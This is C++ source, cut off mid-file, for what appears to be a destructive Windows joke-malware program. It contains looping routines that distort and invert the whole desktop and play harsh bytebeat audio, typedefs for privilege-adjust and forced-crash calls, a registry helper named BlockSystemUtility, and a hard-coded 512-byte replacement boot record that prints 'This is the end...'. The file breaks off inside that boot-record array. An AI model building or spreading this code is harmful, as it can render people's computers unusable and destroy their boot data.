#include <windows.h>
#include <mmsystem.h>
#include <cmath>

#pragma comment(lib, "winmm.lib")
typedef LONG(NTAPI* NRHEdef)(LONG, ULONG, ULONG, PULONG_PTR, ULONG, PULONG);
typedef LONG(NTAPI* RAPdef)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef NTSTATUS(NTAPI* RSPICdef)(BOOLEAN NewValue, PBOOLEAN OldValue, BOOLEAN IsWinlogon);
VOID WINAPI Sound1() {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);

    char buffer[8000 * 30] = {};
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        buffer[t] = static_cast<char>((t >> 2) | ((t >> 9) + t));
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    Sleep(30000);
    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
}
VOID WINAPI Sound2() {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);

    char buffer[8000 * 30] = {};
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        buffer[t] = static_cast<char>((((t >> 4) & t) ^ ((t * t) >> 3) ^ (t >> 18)) | (~t >> 4));
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    Sleep(30000);
    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
}
VOID WINAPI Sound3() {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 16000, 16000, 1, 8, 0 };
    waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);

    char buffer[16000 * 30] = {};
    for (DWORD t = 1; t < sizeof(buffer); ++t) {
        DWORD shift = (t < 32) ? (t >> t) : 0;
        buffer[t] = static_cast<char>(((shift | (t >> 1)) * 0x4000) / t);
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    Sleep(30000);
    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
}
VOID WINAPI Sound4() {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 44100, 44100, 1, 8, 0 };
    waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);

    const DWORD size = 44100 * 30;
    char* buffer = new char[size]();
    for (DWORD t = 0; t < size; ++t) {
        DWORD s = (t >> 11) & 31;
        buffer[t] = static_cast<char>(((((t >> 1) * (0xF & (591751328 >> ((t >> 8) & 0x1C)))) | (((t >> 1) >> s) ^ (t >> 12))) + ((t >> 4) & (t & 0x18)) * t));
    }

    WAVEHDR header = { buffer, size, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    Sleep(30000);
    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    delete[] buffer;
}
VOID WINAPI Sound5() {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);

    char buffer[8000 * 30] = {};
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        buffer[t] = static_cast<char>(((t * (3 + (1 ^ (5 & (t >> 10)))) * (5 + (3 & (t >> 14)))) >> (3 & (t >> 9))) | ((t | (t * 3)) >> 5));
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    Sleep(30000);
    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
}
VOID WINAPI Sound6() {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);

    char buffer[8000 * 30] = {};
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        DWORD denom = (t == 0) ? 1 : t;
        buffer[t] = static_cast<char>((t * t / (1 + ((t >> 9) & (t >> 8)))) / denom);
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    Sleep(30000);
    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
}
VOID WINAPI Sound7() {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);

    char buffer[8000 * 30] = {};
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        DWORD denom = (t == 0) ? 1 : t;
        buffer[t] = static_cast<char>(((t * t / (1 + ((t >> 9) & (t >> 8)))) / denom) * t);
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    Sleep(30000);
    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
}
VOID WINAPI Sound8() {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);

    char buffer[8000 * 30] = {};
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        DWORD m = (t & 4096) ? ((t % 65536 < 59392) ? 7 : (t & 7)) : 16;
        DWORD s1 = 3 & (t >> ((t & 2048) ? 2 : 10));
        DWORD s2 = (t & 16384) ? ((t & 4096) ? 10 : 3) : 2;
        buffer[t] = static_cast<char>((((t * (m + (1 & (t >> 14)))) >> s1) | (t >> s2)) + (t & (t >> 5)));
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    Sleep(30000);
    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
}
VOID WINAPI Sound9() {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 11025, 11025, 1, 8, 0 };
    waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);

    char buffer[11025 * 30] = {};
    for (DWORD t = 0; t < sizeof(buffer); ++t) {
        buffer[t] = static_cast<char>((((t * (((t >> 7) | (t >> 9)) & 30)) & (t << 1)) * t) & (t >> 5));
    }

    WAVEHDR header = { buffer, sizeof(buffer), 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    Sleep(30000);
    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
}
DWORD WINAPI Shader1(LPVOID lpParam) {
    while (1) {
        HDC hdc = GetDC(HWND_DESKTOP);
        int sw = GetSystemMetrics(SM_CXSCREEN), sh = GetSystemMetrics(SM_CYSCREEN);
        BitBlt(hdc, rand() % 5, rand() % 5, rand() % sw, rand() % sh, hdc, rand() % 5, rand() % 5, SRCPAINT);
        ReleaseDC(0, hdc);
    }
    return 0;
}
struct HSL {
    float h, s, l;
};

HSL RGBtoHSL(COLORREF rgb) {
    float r = GetBValue(rgb) / 255.0f;
    float g = GetGValue(rgb) / 255.0f;
    float b = GetRValue(rgb) / 255.0f;
    float maxVal = max(r, max(g, b));
    float minVal = min(r, min(g, b));
    float h = 0.0f, s = 0.0f, l = (maxVal + minVal) / 2.0f;

    if (maxVal != minVal) {
        float d = maxVal - minVal;
        s = (l > 0.5f) ? d / (2.0f - maxVal - minVal) : d / (maxVal + minVal);
        if (maxVal == r) h = (g - b) / d + (g < b ? 6.0f : 0.0f);
        else if (maxVal == g) h = (b - r) / d + 2.0f;
        else h = (r - g) / d + 4.0f;
        h /= 6.0f;
    }
    return { h, s, l };
}

float HueToRGB(float p, float q, float t) {
    if (t < 0.0f) t += 1.0f;
    if (t > 1.0f) t -= 1.0f;
    if (t < 1.0f / 6.0f) return p + (q - p) * 6.0f * t;
    if (t < 1.0f / 2.0f) return q;
    if (t < 2.0f / 3.0f) return p + (q - p) * (2.0f / 3.0f - t) * 6.0f;
    return p;
}

COLORREF HSLtoRGB(float h, float s, float l) {
    float r, g, b;
    if (s == 0.0f) {
        r = g = b = l;
    }
    else {
        float q = (l < 0.5f) ? (l * (1.0f + s)) : (l + s - l * s);
        float p = 2.0f * l - q;
        r = HueToRGB(p, q, h + 1.0f / 3.0f);
        g = HueToRGB(p, q, h);
        b = HueToRGB(p, q, h - 1.0f / 3.0f);
    }
    return RGB((BYTE)(b * 255.0f), (BYTE)(g * 255.0f), (BYTE)(r * 255.0f));
}

DWORD WINAPI Circle(LPVOID lpParam) {
    int x = 10, y = 10;
    int dx = 1, dy = 1;
    while (1) {
        HDC hdc = GetDC(0);
        x += dx * 10;
        y += dy * 10;
        HBRUSH hBrush = CreateSolidBrush(RGB(rand() % 255, rand() % 255, rand() % 255));
        SelectObject(hdc, hBrush);

        if (x != 0 && y != 0) {
            Pie(hdc, x, y, x + 200, y + 200, rand() % x, rand() % y, rand() % x, rand() % y);
        }

        if (y >= GetSystemMetrics(SM_CYSCREEN)) dy = -1;
        if (x >= GetSystemMetrics(SM_CXSCREEN)) dx = -1;
        if (y <= 0) dy = 1;
        if (x <= 0) dx = 1;

        DeleteObject(hBrush);
        ReleaseDC(0, hdc);
        Sleep(10);
    }
    return 0;
}

DWORD WINAPI Payload1(LPVOID lpParam) {
    HDC hdcScreen = GetDC(0);
    HDC hdcMem = CreateCompatibleDC(hdcScreen);
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    BITMAPINFO bmi = {};
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = h;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;

    COLORREF* pixels = nullptr;
    HBITMAP hbm = CreateDIBSection(hdcScreen, &bmi, DIB_RGB_COLORS, (void**)&pixels, nullptr, 0);
    SelectObject(hdcMem, hbm);
    ReleaseDC(0, hdcScreen);

    int frame = 0;
    while (1) {
        HDC hdc = GetDC(0);
        BitBlt(hdcMem, 0, 0, w, h, hdc, 0, 0, SRCCOPY);

        for (int x = 0; x < w; ++x) {
            float sShift = (float)(x % 20) / 200.0f;
            for (int y = 0; y < h; ++y) {
                int idx = y * w + x;
                HSL hsl = RGBtoHSL(pixels[idx]);
                hsl.h = fmodf(hsl.h + ((float)y / (float)h) * 0.15f + (float)(frame + y) / 400.0f, 1.0f);
                hsl.s = fmodf(hsl.s + sShift, 1.0f);
                hsl.l = fmodf(hsl.l + (float)(y % 10) / 100.0f, 1.0f);
                pixels[idx] = HSLtoRGB(hsl.h, hsl.s, hsl.l);
            }
        }

        frame += 4;
        BitBlt(hdc, 0, 0, w, h, hdcMem, 0, 0, SRCCOPY);
        ReleaseDC(0, hdc);
    }
    return 0;
}
DWORD WINAPI Shader2(LPVOID lpParam) {
    HDC hdcScreen = GetDC(0);
    HDC hdcMem = CreateCompatibleDC(hdcScreen);
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    BITMAPINFO bmi = {};
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = -h;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;

    COLORREF* pixels = nullptr;
    HBITMAP hbm = CreateDIBSection(hdcScreen, &bmi, DIB_RGB_COLORS, (void**)&pixels, nullptr, 0);
    SelectObject(hdcMem, hbm);
    ReleaseDC(0, hdcScreen);

    COLORREF palette[8];
    for (int i = 0; i < 8; ++i) {
        palette[i] = RGB(rand() % 256, rand() % 256, rand() % 256);
    }

    int seed1 = (rand() % 7) + 1;
    int seed2 = (rand() % 7) + 1;
    for (int y = 0; y < h; ++y) {
        for (int x = 0; x < w; ++x) {
            int idx = ((x ^ y) / seed1 + (x * y) / (seed2 * 16)) & 7;
            pixels[y * w + x] = palette[idx];
        }
    }

    int offsetY = 0;
    while (1) {
        HDC hdc = GetDC(0);
        BitBlt(hdc, 0, offsetY, w, h - offsetY, hdcMem, 0, 0, SRCCOPY);
        if (offsetY > 0) {
            BitBlt(hdc, 0, 0, w, offsetY, hdcMem, 0, h - offsetY, SRCCOPY);
        }
        ReleaseDC(0, hdc);

        offsetY = (offsetY + 8) % h;
        Sleep(10);
    }
    return 0;
}
DWORD WINAPI Payload2(LPVOID lpParam) {
    HDC hdcScreen = GetDC(0);
    HDC hdcMem = CreateCompatibleDC(hdcScreen);
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    BITMAPINFO bmi = {};
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = -h;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;

    COLORREF* pixels = nullptr;
    HBITMAP hbm = CreateDIBSection(hdcScreen, &bmi, DIB_RGB_COLORS, (void**)&pixels, nullptr, 0);
    SelectObject(hdcMem, hbm);
    ReleaseDC(0, hdcScreen);

    int* iterMap = new int[w * h];
    const int maxIter = 48;
    for (int py = 0; py < h; ++py) {
        double y0 = ((double)py / h) * 2.4 - 1.2;
        for (int px = 0; px < w; ++px) {
            double x0 = ((double)px / w) * 3.5 - 2.5;
            double x = 0.0, y = 0.0;
            int iter = 0;
            while (x * x + y * y <= 4.0 && iter < maxIter) {
                double xtemp = x * x - y * y + x0;
                y = 2.0 * x * y + y0;
                x = xtemp;
                iter++;
            }
            iterMap[py * w + px] = iter;
        }
    }

    LPCTSTR icons[] = { IDI_ERROR, IDI_WARNING, IDI_INFORMATION, IDI_QUESTION, IDI_APPLICATION, IDI_SHIELD };
    int shift = 0;

    while (1) {
        for (int i = 0; i < w * h; ++i) {
            int iter = iterMap[i];
            if (iter == maxIter) {
                pixels[i] = RGB(0, 0, 0);
            }
            else {
                BYTE r = (BYTE)((iter * 9 + shift) % 256);
                BYTE g = (BYTE)((iter * 5 + shift * 2) % 256);
                BYTE b = (BYTE)((iter * 13 + shift * 3) % 256);
                pixels[i] = RGB(b, g, r);
            }
        }

        for (int k = 0; k < 5; ++k) {
            HICON hIcon = LoadIcon(NULL, icons[rand() % 6]);
            DrawIcon(hdcMem, rand() % w, rand() % h, hIcon);
        }

        HDC hdc = GetDC(0);
        BitBlt(hdc, 0, 0, w, h, hdcMem, 0, 0, SRCCOPY);
        ReleaseDC(0, hdc);

        shift += 6;
        Sleep(10);
    }
    return 0;
}
DWORD WINAPI Shader3(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    while (1) {
        HDC hdc = GetDC(0);
        SetStretchBltMode(hdc, HALFTONE);
        StretchBlt(hdc, 20, 20, w - 40, h - 40, hdc, 0, 0, w, h, SRCCOPY);
        StretchBlt(hdc, -20, -20, w + 40, h + 40, hdc, 0, 0, w, h, SRCCOPY);

        HBRUSH hBrush = CreateSolidBrush(RGB(rand() % 256, rand() % 256, rand() % 256));
        SelectObject(hdc, hBrush);
        PatBlt(hdc, 0, 0, w, h, PATINVERT);
        DeleteObject(hBrush);

        ReleaseDC(0, hdc);
        Sleep(0);
    }
    return 0;
}
DWORD WINAPI Payload4(LPVOID lpParam) {
    HDC hdcScreen = GetDC(0);
    HDC hdcSrc = CreateCompatibleDC(hdcScreen);
    HDC hdcDst = CreateCompatibleDC(hdcScreen);
    int screenW = GetSystemMetrics(SM_CXSCREEN);
    int screenH = GetSystemMetrics(SM_CYSCREEN);

    BITMAPINFO bmi = {};
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = screenW;
    bmi.bmiHeader.biHeight = -screenH;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;

    COLORREF* srcPixels = nullptr;
    COLORREF* dstPixels = nullptr;
    HBITMAP hbmSrc = CreateDIBSection(hdcScreen, &bmi, DIB_RGB_COLORS, (void**)&srcPixels, nullptr, 0);
    HBITMAP hbmDst = CreateDIBSection(hdcScreen, &bmi, DIB_RGB_COLORS, (void**)&dstPixels, nullptr, 0);
    SelectObject(hdcSrc, hbmSrc);
    SelectObject(hdcDst, hbmDst);
    ReleaseDC(0, hdcScreen);

    int fsd = 0;
    while (1) {
        HDC hdc = GetDC(0);
        BitBlt(hdcSrc, 0, 0, screenW, screenH, hdc, 0, 0, SRCCOPY);

        fsd += 100;
        int num = screenW - fsd;
        int num2 = screenH - fsd;

        if (num > 0 && num2 > 0) {
            double num3 = (double)screenW / (double)num;
            double num4 = (double)screenH / (double)num2;

            for (int j = 0; j < num2; ++j) {
                int num6 = (int)floor((double)j * num4);
                int num8 = (num6 + 1 >= screenH) ? num6 : (num6 + 1);
                double num10 = (double)j * num4 - (double)num6;
                double num12 = 1.0 - num10;

                for (int i = 0; i < num; ++i) {
                    int num5 = (int)floor((double)i * num3);
                    int num7 = (num5 + 1 >= screenW) ? num5 : (num5 + 1);
                    double num9 = (double)i * num3 - (double)num5;
                    double num11 = 1.0 - num9;

                    COLORREF c1 = srcPixels[num6 * screenW + num5];
                    COLORREF c2 = srcPixels[num6 * screenW + num7];
                    COLORREF c3 = srcPixels[num8 * screenW + num5];
                    COLORREF c4 = srcPixels[num8 * screenW + num7];

                    BYTE b1 = (BYTE)(num11 * GetRValue(c1) + num9 * GetRValue(c2));
                    BYTE b2 = (BYTE)(num11 * GetRValue(c3) + num9 * GetRValue(c4));
                    BYTE blue = (BYTE)((BYTE)(num12 * b1 + num10 * b2) + (32 + rand() % 33));

                    b1 = (BYTE)(num11 * GetGValue(c1) + num9 * GetGValue(c2));
                    b2 = (BYTE)(num11 * GetGValue(c3) + num9 * GetGValue(c4));
                    BYTE green = (BYTE)((BYTE)(num12 * b1 + num10 * b2) + (32 + rand() % 33));

                    b1 = (BYTE)(num11 * GetBValue(c1) + num9 * GetBValue(c2));
                    b2 = (BYTE)(num11 * GetBValue(c3) + num9 * GetBValue(c4));
                    BYTE red = (BYTE)((BYTE)(num12 * b1 + num10 * b2) + (32 + rand() % 33));

                    dstPixels[j * screenW + i] = RGB(blue, green, red);
                }
            }

            StretchBlt(hdc, 0, 0, screenW, screenH, hdcDst, 0, 0, num, num2, SRCCOPY);
        }
        else {
            fsd = 0;
        }

        ReleaseDC(0, hdc);
        Sleep(0);
    }
    return 0;
}
DWORD WINAPI Shader4(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    int totalPixels = w * h;
    BYTE* bits = (BYTE*)VirtualAlloc(NULL, (h + 1) * w * 4, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    LPCTSTR icons[] = { IDI_ERROR, IDI_WARNING, IDI_INFORMATION, IDI_QUESTION, IDI_APPLICATION, IDI_SHIELD };
    while (true) {
        HDC hdc = GetDC(NULL);
        HDC hdcMem = CreateCompatibleDC(hdc);
        HBITMAP hbm = CreateBitmap(w, h, 1, 32, bits);
        SelectObject(hdcMem, hbm);
        BitBlt(hdcMem, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
        GetBitmapBits(hbm, totalPixels * 4, bits);
        int r = rand() % 3;
        int channelOffset = (r == 0) ? 2 : ((r == 1) ? 1 : 0);
        for (int i = 0; i < totalPixels; i++) {
            bits[(i * 4) + channelOffset] = (BYTE)i;
        }
        SetBitmapBits(hbm, totalPixels * 4, bits);
        for (int k = 0; k < 5; k++) {
            DrawIcon(hdcMem, rand() % w, rand() % h, LoadIcon(NULL, icons[rand() % 6]));
        }
        BitBlt(hdc, 0, 0, w, h, hdcMem, 0, 0, SRCCOPY);
        ReleaseDC(NULL, hdc);
        DeleteDC(hdcMem);
        DeleteObject(hbm);
    }
    return 0;
}
DWORD WINAPI Payload5(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    int dvdX = 50, dvdY = 50;
    int dx = 6, dy = 6;
    float hue = 0.0f;

    HFONT hFont = CreateFontA(48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
        DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
        DEFAULT_QUALITY, DEFAULT_PITCH | FF_SWISS, "Arial");

    while (1) {
        HDC hdc = GetDC(HWND_DESKTOP);

        BitBlt(hdc, rand() % 5, rand() % 5, rand() % sw, rand() % sh, hdc, rand() % 5, rand() % 5, SRCCOPY);

        HBRUSH hTint = CreateSolidBrush(HSLtoRGB(hue, 1.0f, 0.5f));
        SelectObject(hdc, hTint);
        PatBlt(hdc, 0, 0, sw, sh, PATINVERT);
        DeleteObject(hTint);

        if (rand() % 2 == 0) {
            PatBlt(hdc, 0, rand() % sh, sw, (rand() % 15) + 2, DSTINVERT);
        }
        else {
            PatBlt(hdc, rand() % sw, 0, (rand() % 15) + 2, sh, DSTINVERT);
        }

        SelectObject(hdc, hFont);
        SetBkMode(hdc, TRANSPARENT);
        SetTextColor(hdc, HSLtoRGB(fmodf(hue + 0.5f, 1.0f), 1.0f, 0.5f));
        TextOutA(hdc, dvdX, dvdY, "Windows.exe", 11);

        dvdX += dx;
        dvdY += dy;
        if (dvdX <= 0 || dvdX + 280 >= sw) dx = -dx;
        if (dvdY <= 0 || dvdY + 50 >= sh) dy = -dy;

        hue = fmodf(hue + 0.02f, 1.0f);
        ReleaseDC(0, hdc);
        Sleep(10);
    }
    return 0;
}
DWORD WINAPI Shader6(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    float hue = 0.0f;

    while (1) {
        HDC hdc = GetDC(0);

        HBRUSH hTint = CreateSolidBrush(HSLtoRGB(hue, 1.0f, 0.5f));
        SelectObject(hdc, hTint);
        PatBlt(hdc, 0, 0, w, h, PATINVERT);
        DeleteObject(hTint);

        int rx = (rand() % 350) + 30;
        int ry = (rand() % 350) + 30;
        if (rand() % 2 == 0) rx /= (rand() % 3) + 2;
        else ry /= (rand() % 3) + 2;

        int x1 = rand() % w;
        int y1 = rand() % h;
        int x2 = x1 + rx;
        int y2 = y1 + ry;

        int cx = x1 + rx / 2;
        int cy = y1 + ry / 2;
        double a1 = (rand() % 360) * 3.14159265 / 180.0;
        double a2 = a1 + ((rand() % 180) + 60) * 3.14159265 / 180.0;

        int x3 = cx + (int)(cos(a1) * 100);
        int y3 = cy + (int)(sin(a1) * 100);
        int x4 = cx + (int)(cos(a2) * 100);
        int y4 = cy + (int)(sin(a2) * 100);

        HBRUSH hPie = CreateSolidBrush(RGB(rand() % 256, rand() % 256, rand() % 256));
        SelectObject(hdc, hPie);
        Pie(hdc, x1, y1, x2, y2, x3, y3, x4, y4);
        DeleteObject(hPie);

        hue = fmodf(hue + 0.015f, 1.0f);
        ReleaseDC(0, hdc);
        Sleep(10);
    }
    return 0;
}
#include <string>
#include <vector>

void Format() {
    UINT oldErrorMode = SetErrorMode(SEM_FAILCRITICALERRORS | SEM_NOOPENFILEERRORBOX);

    DWORD bufferSize = GetLogicalDriveStringsW(0, NULL);
    if (bufferSize != 0) {
        std::vector<wchar_t> buffer(bufferSize);
        DWORD result = GetLogicalDriveStringsW(bufferSize, buffer.data());

        if (result > 0 && result <= bufferSize) {
            wchar_t* drivePtr = buffer.data();
            while (*drivePtr) {
                std::wstring drive(drivePtr);
                UINT driveType = GetDriveTypeW(drive.c_str());

                wchar_t fileSystemNameBuffer[MAX_PATH] = { 0 };
                DWORD maxComponentLength = 0;
                DWORD fileSystemFlags = 0;
                BOOL success = GetVolumeInformationW(
                    drive.c_str(),
                    NULL, 0,
                    NULL,
                    &maxComponentLength,
                    &fileSystemFlags,
                    fileSystemNameBuffer, MAX_PATH
                );

                if (success) {
                }

                drivePtr += wcslen(drivePtr) + 1;
            }
        }
    }

    SetErrorMode(oldErrorMode);
}
void BlockSystemUtility(const char* subKey, const char* valueName, DWORD valueData) {
    HKEY hKey;
    if (RegCreateKeyExA(HKEY_CURRENT_USER, subKey, 0, NULL, REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, valueName, 0, REG_DWORD, (const BYTE*)&valueData, sizeof(DWORD));
        RegCloseKey(hKey);
    }
}
unsigned char mbr[512] = {
    0xFA, 0x31, 0xC0, 0x8E, 0xD8, 0x8E, 0xC0, 0x8E, 0xD0, 0xBC, 0x00, 0x7C,
    0xFB, 0xB8, 0x03, 0x00, 0xCD, 0x10, 0xB8, 0x00, 0x06, 0xB7, 0x1F, 0x31,
    0xC9, 0xBA, 0x4F, 0x18, 0xCD, 0x10, 0xB4, 0x02, 0x30, 0xFF, 0xBA, 0x12,
    0x0A, 0xCD, 0x10, 0xBE, 0x39, 0x7C, 0xB4, 0x0E, 0xAC, 0x08, 0xC0, 0x74,
    0x04, 0xCD, 0x10, 0xEB, 0xF7, 0xF4, 0xEB, 0xFD, 0x00, 0x54, 0x68, 0x69,
    0x73, 0x20, 0x69, 0x73, 0x20, 0x74, 0x68, 0x65, 0x20, 0x65, 0x6E, 0x64,
    0x2E, 0x2E, 0x2E, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
